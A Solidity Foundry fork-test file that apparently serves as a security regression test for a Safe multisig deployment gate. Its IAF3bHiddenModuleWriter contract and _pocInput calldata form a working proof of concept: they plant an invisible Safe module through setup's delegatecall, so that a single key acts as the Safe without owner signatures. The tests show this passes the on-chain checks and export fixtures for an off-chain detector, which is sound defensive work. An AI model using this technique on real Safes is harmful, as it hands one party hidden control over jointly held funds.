// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

import {Vm} from "forge-std/Vm.sol";
import {console2} from "forge-std/console2.sol";
import {Portal9Cfg} from "../../../script/Portal9DeployBase.sol";
import {ArcForkRpc} from "../../arc/ArcForkRpc.sol";
import {SafeV141Fixture, ISafeV141, ISafeProxyFactoryV141} from "./SafeV141.sol";
import {SafeProxyCodeHarness} from "./SafeProxyCodeFork.t.sol";

/// @notice What a Safe creator can pass as `setup`'s (to, data): Safe's `setup` DELEGATECALLs `to` with `data`, so this
///         runs in the new Safe's storage. It writes `modules[key] = 1` WITHOUT linking `key` from the sentinel.
///         `getModulesPaginated` walks the linked list from the sentinel, so it never sees `key`;
///         `execTransactionFromModule` only checks `modules[msg.sender] != 0` (and `!= SENTINEL`), so it accepts it.
contract IAF3bHiddenModuleWriter {
    /// @dev ModuleManager's `mapping(address => address) internal modules` is slot 1 (Singleton's slot 0 before it),
    ///      the same in v1.4.1 and v1.5.0.
    function write(address key) external {
        bytes32 slot = keccak256(abi.encode(key, uint256(1)));
        assembly {
            sstore(slot, 1)
        }
    }
}

interface ISafeModuleExec {
    function execTransactionFromModule(address to, uint256 value, bytes memory data, uint8 operation)
        external
        returns (bool);
    function isModuleEnabled(address module) external view returns (bool);
    function getModulesPaginated(address start, uint256 pageSize) external view returns (address[] memory, address);
}

/// @notice Records who called it: stands for any §7 power the Safe address holds.
contract IAF3bOnlySafeTarget {
    address public lastCaller;

    function poke() external {
        lastCaller = msg.sender;
    }
}

/// @title SafeSetupDelegatecallFork - IA-F3b: a REAL SafeProxy that hides a module, on Arc's real Safe contracts
/// @notice IA-F3 question 1 (IA_R3_REPORT.md), M: Medium, fixed before G-IA. The Safe is a real proxy from its version's
///         canonical SafeProxyFactory, created exactly as the Safe UI does (`createProxyWithNonce` + `setup`), on a
///         listed SafeL2 singleton, 2-of-3, the version's handler. The ONLY difference: `setup`'s (to, data) delegatecall
///         writes an unlinked module entry. It passes EVERY on-chain check the gate has (all `N_SAFE_CHECKS`, the
///         nonce check included: nothing has executed; round 8 T2: on v1.4.1, the one version the deploy takes), and
///         one key then acts as the Safe with no owner signature.
///         THIS TEST ASSERTS THAT THE HOLE EXISTS ON CHAIN, BY DESIGN: mappings are not enumerable, so no view and no
///         storage read the gate can make sees the entry. The fix is off chain: `tools/deploy-config/safe_creation.py`
///         verifies the Safe's creation transaction (runbook §5.1 / §5.3) and refuses this one, whose calldata
///         `test_IAF3b_fork_exportPocFixture` exports to `tools/deploy-config/fixtures/`.
contract SafeSetupDelegatecallForkTest is SafeV141Fixture {
    uint256 constant PIN = 23_926_200;
    address constant KEY = address(0x00000000000000000000000000000000DeaDBeef); // TEST-ONLY: the hidden module
    /// @dev The writer sits at a fixed address (etched), so the exported calldata is reproducible.
    address constant WRITER = address(0x00000000000000000000000000000000F3B0f3B0);
    address constant SENTINEL = address(0x1);
    uint256 constant SALT_NONCE = 0xF3B;
    /// @dev keccak256 of the v1.4.1 PoC's `createProxyWithNonce` calldata, the `input` of
    ///      tools/deploy-config/fixtures/poc-hidden-module-v141.json (the fixture and this test must agree).
    bytes32 constant POC_INPUT_HASH = 0xcabe21d10f09441a55336f8eaade0f68208ae68953dd4ea8bf378e14762336f7;

    SafeProxyCodeHarness h;
    Portal9Cfg cfg; // the committed config, its null addresses filled with TEST-ONLY stand-ins

    function setUp() public {
        vm.createSelectFork(ArcForkRpc.url(), PIN);
        h = new SafeProxyCodeHarness();
        cfg = h.load();
        cfg.pauser = address(0x9A05E00000000000000000000000000000009A05);
        cfg.deployer = address(0xDe91000000000000000000000000000000000DE9);
        cfg.buybackWallet = address(0xb0B0000000000000000000000000000000000B0B);
        cfg.teamWallet = address(0x7Ea000000000000000000000000000000000007e);
        cfg.safeCreationTx = bytes32(uint256(0x5AFEC4EA7E)); // IA-M2: TEST-ONLY stand-in (forge never fetches it)
        vm.etch(WRITER, type(IAF3bHiddenModuleWriter).runtimeCode);
    }

    function _owners() internal pure returns (address[] memory owners) {
        owners = new address[](3);
        owners[0] = SAFE_OWNER_A;
        owners[1] = SAFE_OWNER_B;
        owners[2] = SAFE_OWNER_C;
    }

    /// @dev The backdoored creation: the Safe UI's call, except for setup's (to, data).
    function _pocInput(address singleton, address handler) internal pure returns (bytes memory) {
        bytes memory init = abi.encodeCall(
            ISafeV141.setup,
            (
                _owners(),
                2,
                WRITER,
                abi.encodeCall(IAF3bHiddenModuleWriter.write, (KEY)),
                handler,
                address(0),
                0,
                payable(address(0))
            )
        );
        return abi.encodeCall(ISafeProxyFactoryV141.createProxyWithNonce, (singleton, init, SALT_NONCE));
    }

    function _create(address factory, bytes memory input) internal returns (address safe) {
        (bool ok, bytes memory r) = factory.call(input);
        require(ok, "createProxyWithNonce");
        safe = abi.decode(r, (address));
    }

    /// @notice IA-F3b regression: on v1.4.1 and v1.5.0 (SafeL2 singletons), the backdoored Safe passes every check of
    ///         the gate, `getModulesPaginated` lists nothing, and KEY alone calls a target as the Safe. Round 8 (T2):
    ///         on v1.4.1, the deploy's version, every check and the gate pass; on v1.5.0 every check but 15 (the deploy
    ///         version) passes, and check 15 refuses it for its version, not its module.
    function test_IAF3b_fork_hiddenModulePassesEveryOnChainCheck() public {
        address[2] memory factories = [SAFE_PROXY_FACTORY, SAFE150_PROXY_FACTORY];
        address[2] memory singletons = [SAFE_SINGLETON_L2, SAFE150_SINGLETON_L2];
        address[2] memory handlers = [SAFE_FALLBACK_HANDLER, SAFE150_FALLBACK_HANDLER];
        for (uint256 i; i < 2; ++i) {
            address safe = _create(factories[i], _pocInput(singletons[i], handlers[i]));
            Portal9Cfg memory c = cfg;
            c.safe = safe;

            // A real SafeProxy of a listed singleton: its own code is the config's proxy code for its version.
            assertEq(safe.codehash, cfg.safeProxyCodeHashes[i], "a real SafeProxy of this version");
            assertEq(ISafeV141(safe).nonce(), 0, "nothing executed");

            // No module visible to any view the gate (or anyone) can enumerate...
            (address[] memory mods, address next) = ISafeModuleExec(safe).getModulesPaginated(SENTINEL, 10);
            assertEq(mods.length, 0, "getModulesPaginated lists no module");
            assertEq(next, SENTINEL, "the module list is empty");

            // ... so EVERY check of the gate passes, and the gate itself does not revert (round 8 T2: on v1.4.1; on
            // v1.5.0 every check but the deploy version's, check 15, which refuses the v1.5.0 Safe whatever it hides).
            (bool[] memory ok, string[] memory what) = h.safeChecks(c);
            assertEq(ok.length, 16);
            for (uint256 j; j < 15; ++j) {
                assertTrue(ok[j], what[j]);
            }
            if (i == 0) {
                assertTrue(ok[15], what[15]);
                h.requireReady(c);
            } else {
                assertFalse(ok[15], "check 15: v1.5.0");
                vm.expectRevert(bytes(what[15]));
                h.requireReady(c);
            }

            // But KEY is a module: alone, with no owner signature, it acts as the Safe.
            assertTrue(ISafeModuleExec(safe).isModuleEnabled(KEY), "the hidden module is enabled");
            IAF3bOnlySafeTarget target = new IAF3bOnlySafeTarget();
            vm.prank(KEY);
            assertTrue(
                ISafeModuleExec(safe)
                    .execTransactionFromModule(address(target), 0, abi.encodeCall(IAF3bOnlySafeTarget.poke, ()), 0)
            );
            assertEq(target.lastCaller(), safe, "one key acted as the Safe");
        }
    }

    string constant NONCE_ERR =
        "Portal9: the Safe's nonce() is not the expected number of executed Safe transactions (0 at stages A and B; PORTAL9_SAFE_NONCE for the checker and the canary) (IA-F3b)";

    /// @notice IA-F3b, why check 14 exists: a CLEAN creation (safe_creation.py would admit it) followed by one 2-of-3
    ///         Safe transaction that DELEGATECALLs the same writer plants the same invisible module. Checks 0-13 still
    ///         pass; at stages A and B (expected nonce 0) check 14 refuses it, alone, on v1.4.1 and v1.5.0 (round 8 T2:
    ///         alone of checks 0-14; check 15 refuses the v1.5.0 Safe for its version, fresh or not).
    function test_IAF3b_fork_nonceRefusesAModulePlantedAfterCreation() public {
        address[2] memory singletons = [SAFE_SINGLETON_L2, SAFE150_SINGLETON_L2];
        for (uint256 i; i < 2; ++i) {
            address safe = _newSafe(singletons[i], 2, 0xF3B0 + i);
            Portal9Cfg memory c = cfg;
            c.safe = safe;
            h.setExpectedSafeNonce(0);
            if (i == 0) {
                h.requireReady(c); // fresh: passes
            } else {
                (bool[] memory fresh, string[] memory why) = h.safeChecks(c);
                assertFalse(fresh[15], "fresh v1.5.0: check 15");
                vm.expectRevert(bytes(why[15]));
                h.requireReady(c);
            }
            _safeExec(safe, WRITER, 0, abi.encodeCall(IAF3bHiddenModuleWriter.write, (KEY)), 1);
            assertTrue(ISafeModuleExec(safe).isModuleEnabled(KEY), "the module is planted");
            (address[] memory mods,) = ISafeModuleExec(safe).getModulesPaginated(SENTINEL, 10);
            assertEq(mods.length, 0, "and invisible");
            (bool[] memory ok, string[] memory what) = h.safeChecks(c);
            for (uint256 j; j < 14; ++j) {
                assertTrue(ok[j], what[j]);
            }
            assertEq(what[14], NONCE_ERR);
            vm.expectRevert(bytes(NONCE_ERR));
            h.requireReady(c);
        }
    }

    /// @notice IA-F3b on a real Safe: the checker's expected count must be exact (runbook §5.3: 3 by step 10; here the
    ///         Safe runs 3 transactions). 2 and 4 are refused by check 14; 3 passes. Round 8 (T2): on a v1.4.1 SafeL2 (it
    ///         was the v1.5.0 SafeL2, which check 15 now refuses at any nonce).
    function test_IAF3b_fork_nonceMustEqualTheExpectedCount() public {
        address safe = _newSafe(SAFE_SINGLETON_L2, 2, 0xF3B9);
        Portal9Cfg memory c = cfg;
        c.safe = safe;
        for (uint256 i; i < 3; ++i) {
            _safeExec(safe, safe, 0, abi.encodeCall(ISafeV141.changeThreshold, (2)), 0);
        }
        assertEq(ISafeV141(safe).nonce(), 3);
        h.setExpectedSafeNonce(2);
        vm.expectRevert(bytes(NONCE_ERR));
        h.requireReady(c);
        h.setExpectedSafeNonce(4);
        vm.expectRevert(bytes(NONCE_ERR));
        h.requireReady(c);
        h.setExpectedSafeNonce(3);
        h.requireReady(c);
    }

    /// @notice Exports the v1.4.1 PoC's creation as `safe_creation.py` sees it: the calldata, the Safe, and the receipt's
    ///         logs (`IAF3B_POC` lines, read by tools/deploy-config/fixtures/make_poc_fixture.py). The calldata's hash is
    ///         pinned (POC_INPUT_HASH), so the committed fixture is this test's creation.
    function test_IAF3b_fork_exportPocFixture() public {
        bytes memory input = _pocInput(SAFE_SINGLETON_L2, SAFE_FALLBACK_HANDLER);
        vm.recordLogs();
        address safe = _create(SAFE_PROXY_FACTORY, input);
        Vm.Log[] memory logs = vm.getRecordedLogs();
        console2.log(string.concat("IAF3B_POC safe ", vm.toString(safe)));
        console2.log(string.concat("IAF3B_POC from ", vm.toString(address(this))));
        console2.log(string.concat("IAF3B_POC to ", vm.toString(SAFE_PROXY_FACTORY)));
        console2.log(string.concat("IAF3B_POC block ", vm.toString(block.number)));
        console2.log(string.concat("IAF3B_POC input ", vm.toString(input)));
        for (uint256 i; i < logs.length; ++i) {
            string memory t;
            for (uint256 j; j < logs[i].topics.length; ++j) {
                t = string.concat(t, j == 0 ? "" : ",", vm.toString(logs[i].topics[j]));
            }
            console2.log(
                string.concat("IAF3B_POC log ", vm.toString(logs[i].emitter), " ", t, " ", vm.toString(logs[i].data))
            );
        }
        assertEq(keccak256(input), POC_INPUT_HASH, "the committed fixture's calldata");
    }
}
